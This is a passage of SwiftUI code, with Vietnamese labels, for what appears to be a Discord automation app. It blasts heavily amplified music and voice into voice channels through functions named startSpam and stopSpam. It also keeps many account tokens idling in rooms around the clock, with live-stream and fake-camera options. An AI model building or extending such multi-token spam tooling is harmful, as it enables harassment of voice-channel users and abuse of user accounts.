                .background(Color(UIColor.tertiarySystemGroupedBackground))
                .clipShape(RoundedRectangle(cornerRadius: 14, style: .continuous))
            } else {
                ScrollView {
                    LazyVStack(spacing: 8) {
                        ForEach(Array(musicStream.playlist.enumerated()), id: \.element.id) { index, item in
                            let isCurrent = (musicStream.currentTrackIndex == index)
                            Button {
                                musicStream.selectTrack(index: index)
                            } label: {
                                HStack(spacing: 10) {
                                    ZStack {
                                        RoundedRectangle(cornerRadius: 9, style: .continuous)
                                            .fill(isCurrent ? Color.red.opacity(0.18) : Color(UIColor.secondarySystemGroupedBackground))
                                            .frame(width: 34, height: 34)
                                        if isCurrent && musicStream.isPlaying {
                                            Image(systemName: "waveform")
                                                .font(.system(size: 13, weight: .bold))
                                                .foregroundColor(.red)
                                        } else {
                                            Text("#\(index + 1)")
                                                .font(.system(size: 11, weight: .bold, design: .monospaced))
                                                .foregroundColor(isCurrent ? .red : .secondary)
                                        }
                                    }

                                    VStack(alignment: .leading, spacing: 2) {
                                        Text(item.title)
                                            .font(.system(size: 14, weight: .semibold))
                                            .foregroundColor(isCurrent ? .red : .primary)
                                            .lineLimit(1)
                                        HStack(spacing: 6) {
                                            if item.isPreset {
                                                VoiceStudioUI.microBadge("VIP", bg: Color.orange.opacity(0.18), fg: .orange)
                                            }
                                            Text(item.durationFormatted)
                                                .font(.system(size: 11, design: .monospaced))
                                                .foregroundStyle(.secondary)
                                        }
                                    }

                                    Spacer()

                                    Button {
                                        musicStream.removeTrack(id: item.id)
                                    } label: {
                                        Image(systemName: "trash")
                                            .font(.caption)
                                            .foregroundStyle(.secondary)
                                            .padding(7)
                                            .background(Color(UIColor.secondarySystemGroupedBackground))
                                            .clipShape(Circle())
                                    }
                                }
                                .padding(9)
                                .background(isCurrent ? Color.red.opacity(0.09) : Color(UIColor.tertiarySystemGroupedBackground))
                                .clipShape(RoundedRectangle(cornerRadius: 13, style: .continuous))
                                .overlay(
                                    RoundedRectangle(cornerRadius: 13, style: .continuous)
                                        .stroke(isCurrent ? Color.red.opacity(0.35) : Color.clear, lineWidth: 1)
                                )
                            }
                            .buttonStyle(.plain)
                        }
                    }
                }
                .frame(maxHeight: 220)
            }
        }
    }
}

private struct VoiceCombatEffectsCard: View {
    @EnvironmentObject var musicStream: MusicStreamManager

    var body: some View {
        VoiceStudioUI.card {
            HStack(spacing: 10) {
                VoiceStudioUI.iconSquircle(systemName: "slider.horizontal.3", colors: [Color.orange, Color.red])
                VStack(alignment: .leading, spacing: 1) {
                    Text("Đổi Giọng, Tai Trái/Phải & Khuếch Đại")
                        .font(.system(size: 16, weight: .bold, design: .rounded))
                    Text("Áp dụng thời gian thực cho cả Mic nói & Nhạc đang phát")
                        .font(.caption)
                        .foregroundStyle(.secondary)
                }
                Spacer()
            }

            HStack(spacing: 10) {
                VoiceStudioUI.tactileFeatureTile(
                    title: "MAX GAIN V9",
                    subtitle: "Presence + Xả Cực Căng",
                    icon: "bolt.fill",
                    isOn: musicStream.isMaxMode,
                    activeColor: .red
                ) {
                    withAnimation(.easeInOut(duration: 0.2)) {
                        musicStream.isMaxMode.toggle()
                    }
                }

                VoiceStudioUI.tactileFeatureTile(
                    title: "LỌC ỒN DSP",
                    subtitle: "Khử tạp âm 150Hz–10kHz",
                    icon: "sparkles",
                    isOn: musicStream.isCleanMode,
                    activeColor: .teal
                ) {
                    withAnimation(.easeInOut(duration: 0.2)) {
                        musicStream.isCleanMode.toggle()
                    }
                }
            }

            VoiceChangerEffectSubCard()
            VoiceStereoPanSubCard()
            VoiceAudioFXSubCard()
            VoiceMasterSlidersSubCard()
            VoiceLocalMonitorSubRow()
        }
    }
}

private struct VoiceChangerEffectSubCard: View {
    @EnvironmentObject var musicStream: MusicStreamManager

    var body: some View {
        let safePitch = musicStream.pitchSemitones.isFinite ? musicStream.pitchSemitones : 0
        let safeEchoPct = VoiceStudioUI.safeInt((musicStream.echoAmount.isFinite ? musicStream.echoAmount : 0) * 100)

        VStack(alignment: .leading, spacing: 10) {
            HStack {
                Label("Chỉnh Giọng (Voice Changer)", systemImage: "person.wave.2.fill")
                    .font(.subheadline.weight(.semibold))
                Spacer()
                if musicStream.voicePreset != .normal || musicStream.pitchSemitones != 0 || musicStream.echoAmount > 0 || musicStream.reverbStyle != .studioHall {
                    Button("Về Gốc") {
                        musicStream.voicePreset = .normal
                        musicStream.pitchSemitones = 0
                        musicStream.echoAmount = 0
                        musicStream.reverbStyle = .studioHall
                    }
                    .font(.caption2.bold())
                    .foregroundColor(.purple)
                }
            }

            ScrollView(.horizontal, showsIndicators: false) {
                HStack(spacing: 7) {
                    ForEach(VoiceChangerPreset.allCases) { vp in
                        let selected = (musicStream.voicePreset == vp)
                        Button {
                            withAnimation(.easeInOut(duration: 0.18)) {
                                musicStream.voicePreset = vp
                                if vp == .cavernRoar {
                                    musicStream.reverbStyle = .cavernRoar
                                    if musicStream.echoAmount < 1.5 { musicStream.echoAmount = 1.75 }
                                } else if vp == .echoKaraoke {
                                    musicStream.reverbStyle = .studioHall
                                }
                            }
                        } label: {
                            HStack(spacing: 5) {
                                Image(systemName: vp.icon)
                                    .font(.system(size: 11, weight: .bold))
                                Text(vp.rawValue)
                                    .font(.system(size: 12, weight: .bold, design: .rounded))
                            }
                            .padding(.horizontal, 12)
                            .padding(.vertical, 8)
                            .background(
                                Group {
                                    if selected {
                                        LinearGradient(colors: [.purple, .indigo], startPoint: .leading, endPoint: .trailing)
                                    } else {
                                        Color(UIColor.secondarySystemGroupedBackground)
                                    }
                                }
                            )
                            .foregroundColor(selected ? .white : .primary)
                            .clipShape(Capsule())
                        }
                        .buttonStyle(.plain)
                    }
                }
            }

            VStack(alignment: .leading, spacing: 6) {
                HStack {
                    Text("Tông giọng Trầm / Thanh (Pitch)")
                        .font(.caption.weight(.semibold))
                        .foregroundStyle(.secondary)
                    Spacer()
                    Text(safePitch == 0 ? "0 (Mặc định)" : String(format: "%+.1f bán cung", safePitch))
                        .font(.system(size: 12, weight: .bold, design: .monospaced))
                        .foregroundColor(.purple)
                }
                StudioSmoothSlider(value: $musicStream.pitchSemitones, range: -12.0...12.0, step: 0.5, tint: .purple)
                HStack(spacing: 5) {
                    ForEach([Float(-6.0), Float(-3.0), Float(0.0), Float(4.0), Float(8.0)], id: \.self) { pv in
                        VoiceStudioUI.presetChip(
                            label: pv == 0 ? "0 Gốc" : (pv < 0 ? "\(Int(pv)) Trầm" : "+\(Int(pv)) Thanh"),
                            isSelected: abs(musicStream.pitchSemitones - pv) < 0.25,
                            color: .purple
                        ) { musicStream.pitchSemitones = pv }
                    }
                }
            }

            VStack(alignment: .leading, spacing: 7) {
                HStack {
                    Text("Kiểu Vang & Độ Vang")
                        .font(.caption.weight(.semibold))
                        .foregroundStyle(.secondary)
                    Spacer()
                    Text("\(safeEchoPct)%")
                        .font(.system(size: 12, weight: .bold, design: .monospaced))
                        .foregroundColor(musicStream.reverbStyle == .cavernRoar ? .orange : .indigo)
                }

                HStack(spacing: 6) {
                    ForEach(ReverbStyle.allCases) { rs in
                        let sel = (musicStream.reverbStyle == rs)
                        Button {
                            musicStream.reverbStyle = rs
                            if rs == .cavernRoar && musicStream.echoAmount < 1.2 {
                                musicStream.echoAmount = 1.75
                            }
                        } label: {
                            HStack(spacing: 4) {
                                Image(systemName: rs.icon).font(.system(size: 10.5, weight: .bold))
                                Text(rs.rawValue).font(.system(size: 11, weight: .heavy, design: .rounded))
                            }
                            .frame(maxWidth: .infinity)
                            .padding(.vertical, 6)
                            .background(sel ? (rs == .cavernRoar ? Color.orange : Color.indigo) : Color(UIColor.secondarySystemGroupedBackground), in: Capsule())
                            .foregroundColor(sel ? .white : .primary)
                        }
                        .buttonStyle(.plain)
                    }
                }

                StudioSmoothSlider(value: $musicStream.echoAmount, range: 0.0...2.5, step: 0.05, tint: musicStream.reverbStyle == .cavernRoar ? .orange : .indigo)
                HStack(spacing: 5) {
                    ForEach([Float(0.0), Float(0.6), Float(1.2), Float(1.8), Float(2.5)], id: \.self) { ev in
                        VoiceStudioUI.presetChip(
                            label: ev == 0 ? "0% Khô" : (ev == 2.5 ? "250% Siêu Hút" : "\(Int(ev * 100))%"),
                            isSelected: abs(musicStream.echoAmount - ev) < 0.05,
                            color: musicStream.reverbStyle == .cavernRoar ? .orange : .indigo
                        ) { musicStream.echoAmount = ev }
                    }
                }
            }
        }
        .padding(12)
        .background(Color(UIColor.tertiarySystemGroupedBackground))
        .clipShape(RoundedRectangle(cornerRadius: 14, style: .continuous))
    }
}

private struct VoiceStereoPanSubCard: View {
    @EnvironmentObject var musicStream: MusicStreamManager

    var body: some View {
        let safePan = musicStream.manualPan.isFinite ? musicStream.manualPan : 0
        VStack(alignment: .leading, spacing: 8) {
            HStack {
                Label("Vị Trí Nghe (Tai Trái / Phải / Giữa)", systemImage: "headphones")
                    .font(.subheadline.weight(.semibold))
                Spacer()
                Text(musicStream.earMode == .custom
                     ? (safePan < 0 ? "Trái \(VoiceStudioUI.safeInt(abs(safePan) * 100))%" : (safePan > 0 ? "Phải \(VoiceStudioUI.safeInt(safePan * 100))%" : "Giữa"))
                     : musicStream.earMode.rawValue)
                    .font(.system(size: 12, weight: .heavy, design: .rounded))
                    .foregroundColor(.indigo)
            }

            HStack(spacing: 6) {
                ForEach([StereoEarMode.left, .center, .right, .auto8D]) { em in
                    let sel = (musicStream.earMode == em)
                    Button {
                        withAnimation(.easeInOut(duration: 0.18)) {
                            musicStream.earMode = em
                            if em == .left { musicStream.manualPan = -1.0 }
                            else if em == .center { musicStream.manualPan = 0.0 }
                            else if em == .right { musicStream.manualPan = 1.0 }
                        }
                    } label: {
                        Text(em == .left ? "◀ Tai Trái" : (em == .right ? "Tai Phải ▶" : (em == .center ? "● Ở Giữa" : "🎧 Đảo 8D")))
                            .font(.system(size: 11, weight: .bold, design: .rounded))
                            .frame(maxWidth: .infinity)
                            .padding(.vertical, 8)
                            .background(sel ? Color.indigo : Color(UIColor.secondarySystemGroupedBackground), in: Capsule())
                            .foregroundColor(sel ? .white : .primary)
                    }
                    .buttonStyle(.plain)
                }
            }

            StudioSmoothSlider(
                value: $musicStream.manualPan,
                range: -1.0...1.0,
                step: 0.05,
                tint: .indigo
            ) { val in
                if abs(val) < 0.04 { musicStream.earMode = .center }
                else if val <= -0.96 { musicStream.earMode = .left }
                else if val >= 0.96 { musicStream.earMode = .right }
                else { musicStream.earMode = .custom }
            }

            HStack {
                Text("100% Tai Trái")
                Spacer()
                Text("Cân Bằng Giữa")
                Spacer()
                Text("100% Tai Phải")
            }
            .font(.system(size: 10, weight: .semibold))
            .foregroundStyle(.secondary)
        }
        .padding(12)
        .background(Color(UIColor.tertiarySystemGroupedBackground))
        .clipShape(RoundedRectangle(cornerRadius: 14, style: .continuous))
    }
}

private struct VoiceAudioFXSubCard: View {
    @EnvironmentObject var musicStream: MusicStreamManager

    var body: some View {
        VStack(alignment: .leading, spacing: 8) {
            Text("Chế độ hiệu ứng âm thanh")
                .font(.caption.bold())
                .foregroundStyle(.secondary)

            ScrollView(.horizontal, showsIndicators: false) {
                HStack(spacing: 8) {
                    ForEach(SpamAudioFX.allCases) { fx in
                        let selected = (musicStream.audioFX == fx)
                        Button {
                            withAnimation(.easeInOut(duration: 0.2)) {
                                musicStream.audioFX = fx
                            }
                        } label: {
                            HStack(spacing: 5) {
                                Image(systemName: VoiceStudioUI.fxSymbol(for: fx))
                                    .font(.system(size: 11, weight: .bold))
                                Text(fx.rawValue)
                                    .font(.system(size: 12, weight: .bold, design: .rounded))
                            }
                            .padding(.horizontal, 13)
                            .padding(.vertical, 8)
                            .background(
                                Group {
                                    if selected {
                                        LinearGradient(colors: [.red, .orange], startPoint: .leading, endPoint: .trailing)
                                    } else {
                                        Color(UIColor.tertiarySystemGroupedBackground)
                                    }
                                }
                            )
                            .foregroundColor(selected ? .white : .primary)
                            .clipShape(Capsule())
                        }
                        .buttonStyle(.plain)
                    }
                }
            }
        }
    }
}

private struct VoiceMasterSlidersSubCard: View {
    @EnvironmentObject var musicStream: MusicStreamManager

    var body: some View {
        VStack(spacing: 12) {
            VStack(alignment: .leading, spacing: 6) {
                HStack {
                    Label("Âm lượng gốc (Volume)", systemImage: "speaker.wave.2.fill")
                        .font(.subheadline.weight(.semibold))
                    Spacer()
                    Text("\(VoiceStudioUI.safeInt(musicStream.volume * 100))%")
                        .font(.system(size: 14, weight: .heavy, design: .monospaced))
                        .foregroundColor(.red)
                }
                StudioSmoothSlider(value: $musicStream.volume, range: 0.0...5.0, step: 0.1, tint: .red)
                HStack(spacing: 6) {
                    ForEach([1.0, 2.0, 3.0, 5.0], id: \.self) { v in
                        VoiceStudioUI.presetChip(
                            label: v == 5.0 ? "500% TO" : "\(Int(v * 100))%",
                            isSelected: abs(musicStream.volume - Float(v)) < 0.05,
                            color: .red
                        ) { musicStream.volume = Float(v) }
                    }
                }
            }

            Divider()

            VStack(alignment: .leading, spacing: 6) {
                HStack {
                    Label("Công Suất Xả Mic / Nhạc (dB)", systemImage: "bolt.circle.fill")
                        .font(.subheadline.weight(.semibold))
                    Spacer()
                    Text(AudioDecibels.formatGainDbWithPercent(musicStream.boostDb))
                        .font(.system(size: 13, weight: .heavy, design: .monospaced))
                        .foregroundColor(.orange)
                }
                StudioSmoothSlider(value: $musicStream.boostDb, range: 0.0...1000.0, step: 1.0, tint: .orange)
                HStack(spacing: 5) {
                    ForEach([Float(0), Float(60), Float(250), Float(500), Float(1000)], id: \.self) { b in
                        VoiceStudioUI.presetChip(
                            label: b == 0 ? "0 dB" : (b == 1000 ? "+1000 dB MAX" : "+\(Int(b)) dB"),
                            isSelected: abs(musicStream.boostDb - b) < 2.6,
                            color: .orange
                        ) { musicStream.boostDb = b }
                    }
                }
            }

            Divider()

            VStack(alignment: .leading, spacing: 6) {
                HStack {
                    Label("Độ rõ lời & giọng hát (Vocal Clarity)", systemImage: "waveform.and.mic")
                        .font(.subheadline.weight(.semibold))
                    Spacer()
                    Text("\(VoiceStudioUI.safeInt(musicStream.vocalClarity * 100))%")
                        .font(.system(size: 14, weight: .heavy, design: .monospaced))
                        .foregroundColor(.cyan)
                }
                StudioSmoothSlider(value: $musicStream.vocalClarity, range: 0.5...2.4, step: 0.05, tint: .cyan)
                HStack(spacing: 6) {
                    ForEach([1.0, 1.45, 1.9, 2.4], id: \.self) { c in
                        VoiceStudioUI.presetChip(
                            label: c == 1.0 ? "100% Gốc" : (c == 2.4 ? "240% Siêu Rõ" : "\(Int(c * 100))% Rõ"),
                            isSelected: abs(musicStream.vocalClarity - Float(c)) < 0.03,
                            color: .cyan
                        ) { musicStream.vocalClarity = Float(c) }
                    }
                }
            }

            Divider()

            VStack(alignment: .leading, spacing: 6) {
                HStack {
                    Label("Độ Trầm Giọng & Nhạc (Bass / Warmth)", systemImage: "waveform")
                        .font(.subheadline.weight(.semibold))
                    Spacer()
                    Text("+\(VoiceStudioUI.safeInt(musicStream.bassAmount))")
                        .font(.system(size: 14, weight: .heavy, design: .monospaced))
                        .foregroundColor(.purple)
                }
                StudioSmoothSlider(value: $musicStream.bassAmount, range: 0.0...200.0, step: 5.0, tint: .purple)
                HStack(spacing: 5) {
                    ForEach([0, 50, 100, 150, 200], id: \.self) { b in
                        VoiceStudioUI.presetChip(
                            label: b == 0 ? "Gốc" : (b == 200 ? "+200 Siêu Trầm" : "+\(b)"),
                            isSelected: abs(musicStream.bassAmount - Float(b)) < 4.0,
                            color: .purple
                        ) { musicStream.bassAmount = Float(b) }
                    }
                }
            }
        }
        .padding(12)
        .background(Color(UIColor.tertiarySystemGroupedBackground))
        .clipShape(RoundedRectangle(cornerRadius: 14, style: .continuous))
    }
}

private struct VoiceLocalMonitorSubRow: View {
    @EnvironmentObject var musicStream: MusicStreamManager

    var body: some View {
        HStack(spacing: 12) {
            Image(systemName: "headphones")
                .font(.system(size: 16, weight: .semibold))
                .foregroundColor(.red)
                .frame(width: 32, height: 32)
                .background(Color.red.opacity(0.12))
                .clipShape(Circle())

            VStack(alignment: .leading, spacing: 2) {
                Text("Nghe loa ngoài (Monitor)")
                    .font(.subheadline.weight(.semibold))
                Text("Mặc định TẮT để phát thẳng vào Discord Voice không bị vọng mic.")
                    .font(.caption2)
                    .foregroundStyle(.secondary)
            }
            Spacer()
            Toggle("", isOn: $musicStream.playLocalSpeaker)
                .labelsHidden()
                .tint(.red)
        }
        .padding(12)
        .background(Color(UIColor.tertiarySystemGroupedBackground))
        .clipShape(RoundedRectangle(cornerRadius: 14, style: .continuous))
    }
}

private struct VoiceMusicMainActionCard: View {
    @EnvironmentObject var app: AppState
    @EnvironmentObject var musicStream: MusicStreamManager

    var body: some View {
        if musicStream.isPlaying {
            Button {
                musicStream.stopSpam()
            } label: {
                HStack(spacing: 10) {
                    Image(systemName: "stop.circle.fill")
                        .font(.system(size: 20, weight: .bold))
                    Text("DỪNG PHÁT & RỜI PHÒNG VOICE")
                        .font(.system(size: 15, weight: .heavy, design: .rounded))
                }
                .foregroundColor(.white)
                .frame(maxWidth: .infinity)
                .padding(.vertical, 16)
                .background(LinearGradient(colors: [Color(red: 0.90, green: 0.16, blue: 0.22), Color(red: 0.72, green: 0.10, blue: 0.16)], startPoint: .leading, endPoint: .trailing))
                .clipShape(RoundedRectangle(cornerRadius: 16, style: .continuous))
                .shadow(color: Color.red.opacity(0.35), radius: 10, y: 5)
            }
        } else {
            let canStart = (musicStream.sourceMode == .liveMicOnly || musicStream.isTrackReady)
            Button {
                musicStream.startSpam(app: app)
            } label: {
                HStack(spacing: 10) {
                    Image(systemName: musicStream.sourceMode == .liveMicOnly ? "mic.fill" : "flame.fill")
                        .font(.system(size: 18, weight: .bold))
                    Text(musicStream.sourceMode == .liveMicOnly
                         ? "BẮT ĐẦU NÓI QUA MIC VÀO PHÒNG"
                         : (musicStream.sourceMode == .musicAndMic ? "BẮT ĐẦU XẢ NHẠC + NÓI QUA MIC" : "BẮT ĐẦU XẢ NHẠC SIÊU MƯỢT"))
                        .font(.system(size: 15, weight: .heavy, design: .rounded))
                }
                .foregroundColor(.white)
                .frame(maxWidth: .infinity)
                .padding(.vertical, 16)
                .background(
                    canStart
                    ? LinearGradient(colors: [Color(red: 0.95, green: 0.22, blue: 0.26), Color(red: 1.0, green: 0.48, blue: 0.14)], startPoint: .leading, endPoint: .trailing)
                    : LinearGradient(colors: [Color.gray.opacity(0.6), Color.gray.opacity(0.5)], startPoint: .leading, endPoint: .trailing)
                )
                .clipShape(RoundedRectangle(cornerRadius: 16, style: .continuous))
                .shadow(color: canStart ? Color.red.opacity(0.38) : .clear, radius: 12, y: 6)
            }
            .disabled(!canStart)
        }
    }
}

// ==============================================================================
// MARK: - MODULAR CARDS FOR TAB 2: TREO ROOM 24/7
// ==============================================================================

private struct VoiceTreoHeroCard: View {
    @EnvironmentObject var app: AppState
    @EnvironmentObject var voiceRoom: VoiceRoomManager

    var body: some View {
        let joinedCount = voiceRoom.sessions.filter { $0.isJoined }.count
        let totalCount = voiceRoom.sessions.count
        let activeCount = VoiceStudioUI.activeTokens(in: app).count

        VoiceStudioUI.card(
            borderColor: voiceRoom.isRunning ? Color.green.opacity(0.38) : Color.indigo.opacity(0.18),
            borderWidth: voiceRoom.isRunning ? 1.5 : 1
        ) {
            HStack(spacing: 10) {
                if voiceRoom.isRunning {
                    VoiceLivePulseDot(color: .green, ringSize: 22, dotSize: 10, duration: 1.0)
                } else {
                    Circle()
                        .fill(Color.indigo.opacity(0.6))
                        .frame(width: 10, height: 10)
                }

                VStack(alignment: .leading, spacing: 2) {
                    Text(voiceRoom.isRunning ? "ĐANG TREO PHÒNG 24/7" : "Sẵn Sàng Treo Room")
                        .font(.system(size: 15, weight: .heavy, design: .rounded))
                        .foregroundColor(voiceRoom.isRunning ? .green : .primary)
                    Text(voiceRoom.isRunning
                         ? "Thoát app hoặc khóa màn hình vẫn giữ kết nối & stream"
                         : "Hỗ trợ Go Live + Fake Cam song song • WebRTC DTLS-SRTP")
                        .font(.caption2)
                        .foregroundStyle(.secondary)
                        .lineLimit(1)
                }

                Spacer()

                if voiceRoom.isRunning {
                    HStack(spacing: 4) {
                        if voiceRoom.isStreamEnabled {
                            VoiceStudioUI.microBadge("LIVE", bg: .red)
                        }
                        if voiceRoom.isCamEnabled {
                            VoiceStudioUI.microBadge("CAM", bg: .purple)
                        }
                    }
                }
            }

            if voiceRoom.isRunning {
                HStack(spacing: 10) {
                    VStack(alignment: .leading, spacing: 4) {
                        Text("TRONG PHÒNG")
                            .font(.system(size: 10, weight: .bold))
                            .foregroundStyle(.secondary)
                        Text("\(joinedCount) / \(totalCount)")
                            .font(.system(size: 22, weight: .black, design: .rounded))
                            .foregroundColor(.green)
                            .monospacedDigit()
                    }
                    .frame(maxWidth: .infinity, alignment: .leading)
                    .padding(12)
                    .background(Color.green.opacity(0.10))
                    .clipShape(RoundedRectangle(cornerRadius: 14, style: .continuous))

                    VStack(alignment: .leading, spacing: 4) {
                        Text("THỜI GIAN TREO")
                            .font(.system(size: 10, weight: .bold))
                            .foregroundStyle(.secondary)
                        Text(voiceRoom.formatDuration(voiceRoom.elapsedSeconds))
                            .font(.system(size: 22, weight: .black, design: .monospaced))
                            .foregroundColor(.indigo)
                            .monospacedDigit()
                    }
                    .frame(maxWidth: .infinity, alignment: .leading)
                    .padding(12)
                    .background(Color.indigo.opacity(0.10))
                    .clipShape(RoundedRectangle(cornerRadius: 14, style: .continuous))
                }
            } else {
                HStack(spacing: 8) {
                    VoiceStudioUI.microBadge("\(activeCount) TOKEN", bg: Color.indigo.opacity(0.14), fg: .indigo)
                    VoiceStudioUI.microBadge(voiceRoom.activeProfile.label, bg: Color.purple.opacity(0.14), fg: .purple)
                    Spacer()
                    HStack(spacing: 4) {
                        Image(systemName: "moon.stars.fill").font(.caption2)
                        Text("Chạy nền 24/7").font(.caption2.bold())
                    }
                    .foregroundColor(.teal)
                }
            }
        }
    }
}

private struct VoiceTreoChannelCard: View {
    @EnvironmentObject var voiceRoom: VoiceRoomManager
    @Binding var activeSheet: VoiceRoomActiveSheet?

    var body: some View {
        VoiceStudioUI.card {
            HStack(spacing: 10) {
                VoiceStudioUI.iconSquircle(systemName: "antenna.radiowaves.left.and.right", colors: [Color.indigo, Color.blue])
                VStack(alignment: .leading, spacing: 1) {
                    Text("Máy Chủ & Kênh Thoại")
                        .font(.system(size: 16, weight: .bold, design: .rounded))
                    Text("Dán Channel ID hoặc chọn trực tiếp từ Server")
                        .font(.caption)
                        .foregroundStyle(.secondary)
                }
                Spacer()
                Button {
                    activeSheet = .guildPicker
                } label: {
                    Text(voiceRoom.selectedGuild == nil ? "Chọn Kênh" : "Đổi Kênh")
                        .font(.caption.bold())
                        .foregroundColor(.white)
                        .padding(.horizontal, 12)
                        .padding(.vertical, 7)
                        .background(LinearGradient(colors: [.indigo, .purple], startPoint: .leading, endPoint: .trailing))
                        .clipShape(Capsule())
                }
            }

            HStack(spacing: 8) {
                Image(systemName: "number")
                    .font(.caption.bold())
                    .foregroundStyle(.secondary)
                TextField("Dán Channel ID treo...", text: $voiceRoom.targetChannelId)
                    .textFieldStyle(.plain)
                    .font(.system(size: 14, design: .monospaced))
                    .keyboardType(.numberPad)
                    .onChange(of: voiceRoom.targetChannelId) { newVal in
                        let trimmed = newVal.trimmingCharacters(in: .whitespacesAndNewlines)
                        if let selCh = voiceRoom.selectedChannel, selCh.id != trimmed {
                            voiceRoom.selectedChannel = nil
                            voiceRoom.selectedGuild = nil
                        }
                    }
                if !voiceRoom.targetChannelId.isEmpty {
                    Button {
                        voiceRoom.targetChannelId = ""
                    } label: {
                        Image(systemName: "xmark.circle.fill")
                            .font(.caption)
                            .foregroundStyle(.secondary)
                    }
                }
            }
            .padding(.horizontal, 12)
            .padding(.vertical, 11)
            .background(Color(UIColor.tertiarySystemGroupedBackground))
            .clipShape(RoundedRectangle(cornerRadius: 12, style: .continuous))

            if let g = voiceRoom.selectedGuild, let c = voiceRoom.selectedChannel {
                HStack(spacing: 6) {
                    Image(systemName: "checkmark.circle.fill")
                        .foregroundColor(.green)
                        .font(.caption)
                    Text("\(g.name)  ›  \(c.displayName)")
                        .font(.caption.bold())
                        .foregroundColor(.green)
                        .lineLimit(1)
                    Spacer()
                }
                .padding(.horizontal, 10)
                .padding(.vertical, 8)
                .background(Color.green.opacity(0.12))
                .clipShape(RoundedRectangle(cornerRadius: 10, style: .continuous))
            }
        }
    }
}

private struct VoiceTreoConfigCard: View {
    @EnvironmentObject var app: AppState
    @EnvironmentObject var voiceRoom: VoiceRoomManager

    var body: some View {
        let activeCount = VoiceStudioUI.activeTokens(in: app).count
        let singleList = VoiceStudioUI.singleTokenList(in: app)

        VoiceStudioUI.card {
            HStack(spacing: 10) {
                VoiceStudioUI.iconSquircle(systemName: "slider.horizontal.3", colors: [Color.indigo, Color.purple])
                VStack(alignment: .leading, spacing: 1) {
                    Text("Cấu Hình Phòng & Chất Lượng")
                        .font(.system(size: 16, weight: .bold, design: .rounded))
                    Text(voiceRoom.activeProfile.label)
                        .font(.caption.bold())
                        .foregroundColor(.indigo)
                }
                Spacer()
            }

            HStack(spacing: 8) {
                VoiceStudioUI.tactileOptionPill(
                    title: "Treo Cả Dàn (\(activeCount))",
                    icon: "person.3.fill",
                    isSelected: voiceRoom.multiTokenMode,
                    accent: .indigo
                ) {
                    withAnimation(.easeInOut(duration: 0.2)) { voiceRoom.multiTokenMode = true }
                }

                VoiceStudioUI.tactileOptionPill(
                    title: "1 Token Chính",
                    icon: "person.fill",
                    isSelected: !voiceRoom.multiTokenMode,
                    accent: .indigo
                ) {
                    withAnimation(.easeInOut(duration: 0.2)) { voiceRoom.multiTokenMode = false }
                }
            }

            if !voiceRoom.multiTokenMode, let mainTok = singleList.first {
                HStack(spacing: 6) {
                    Image(systemName: "person.crop.circle.fill")
                        .foregroundColor(.indigo)
                        .font(.caption)
                    Text("Token chính: \(mainTok.username)")
                        .font(.caption.bold())
                        .foregroundStyle(.secondary)
                    Spacer()
                }
                .padding(.horizontal, 10)
                .padding(.vertical, 6)
                .background(Color(UIColor.tertiarySystemGroupedBackground))
                .clipShape(RoundedRectangle(cornerRadius: 9, style: .continuous))
            }

            HStack(spacing: 10) {
                VoiceStudioUI.tactileFeatureTile(
                    title: "Tắt Mic",
                    subtitle: voiceRoom.selfMute ? "Đang tắt tiếng" : "Mic đang mở",
                    icon: voiceRoom.selfMute ? "mic.slash.fill" : "mic.fill",
                    isOn: voiceRoom.selfMute,
                    activeColor: .red
                ) {
                    voiceRoom.updateToggles(mute: !voiceRoom.selfMute, deaf: voiceRoom.selfDeaf, video: voiceRoom.selfVideo)
                }

                VoiceStudioUI.tactileFeatureTile(
                    title: "Điếc Tai",
                    subtitle: voiceRoom.selfDeaf ? "Đang tắt nghe" : "Đang nghe phòng",
                    icon: voiceRoom.selfDeaf ? "speaker.slash.fill" : "headphones",
                    isOn: voiceRoom.selfDeaf,
                    activeColor: .indigo
                ) {
                    voiceRoom.updateToggles(mute: voiceRoom.selfMute, deaf: !voiceRoom.selfDeaf, video: voiceRoom.selfVideo)
                }
            }

            VStack(alignment: .leading, spacing: 8) {
                HStack {
                    Text("Chất lượng Video / Stream")
                        .font(.caption.bold())
                        .foregroundStyle(.secondary)
                    Spacer()
                    Text(voiceRoom.activeProfile.label)
                        .font(.caption2.bold())
                        .foregroundColor(.purple)
                }

                HStack(spacing: 6) {
                    ForEach(TreoVideoQualityMode.allCases) { q in
                        let selected = (voiceRoom.videoQualityMode == q)
                        Button {
                            withAnimation(.easeInOut(duration: 0.2)) {
                                voiceRoom.updateQualityMode(q)
                            }
                        } label: {
                            Text(VoiceStudioUI.shortQualityTitle(q))
                                .font(.system(size: 12, weight: .bold, design: .rounded))
                                .lineLimit(1)
                                .minimumScaleFactor(0.85)
                                .frame(maxWidth: .infinity)
                                .padding(.vertical, 9)
                                .background(
                                    Group {
                                        if selected {
                                            LinearGradient(colors: [.indigo, .purple], startPoint: .leading, endPoint: .trailing)
                                        } else {
                                            Color(UIColor.tertiarySystemGroupedBackground)
                                        }
                                    }
                                )
                                .foregroundColor(selected ? .white : .primary)
                                .clipShape(RoundedRectangle(cornerRadius: 11, style: .continuous))
                        }
                        .buttonStyle(.plain)
                    }
                }
            }
        }
    }
}

private struct VoiceTreoGoLiveCard: View {
    @EnvironmentObject var voiceRoom: VoiceRoomManager
    @Binding var activeSheet: VoiceRoomActiveSheet?

    var body: some View {
        let isLiveActive = voiceRoom.isRunning && voiceRoom.isStreamEnabled
        VoiceStudioUI.card(
            borderColor: isLiveActive ? Color.red.opacity(0.45) : (voiceRoom.isStreamEnabled ? Color.red.opacity(0.22) : Color.primary.opacity(0.07)),
            borderWidth: isLiveActive ? 1.5 : 1
        ) {
            HStack(spacing: 11) {
                VoiceStudioUI.iconSquircle(systemName: "play.tv.fill", colors: [Color(red: 0.95, green: 0.20, blue: 0.30), Color.orange], size: 38)
                VStack(alignment: .leading, spacing: 2) {
                    HStack(spacing: 6) {
                        Text("Go Live Stream")
                            .font(.system(size: 16, weight: .bold, design: .rounded))
                        VoiceStudioUI.microBadge(isLiveActive ? "● ĐANG LIVE" : "LOOP ∞", bg: isLiveActive ? .red : Color.red.opacity(0.14), fg: isLiveActive ? .white : .red)
                    }
                    Text("Video / Ảnh từ App Ảnh (0% GPU nền) hoặc .mp3")
                        .font(.caption2)
                        .foregroundStyle(.secondary)
                        .lineLimit(1)
                }
                Spacer()
                Toggle("", isOn: Binding(
                    get: { voiceRoom.isStreamEnabled },
                    set: { voiceRoom.setStreamEnabled($0) }
                ))
                .labelsHidden()
                .tint(.red)
            }

            if let media = voiceRoom.streamMedia {
                VStack(alignment: .leading, spacing: 8) {
                    HStack(spacing: 10) {
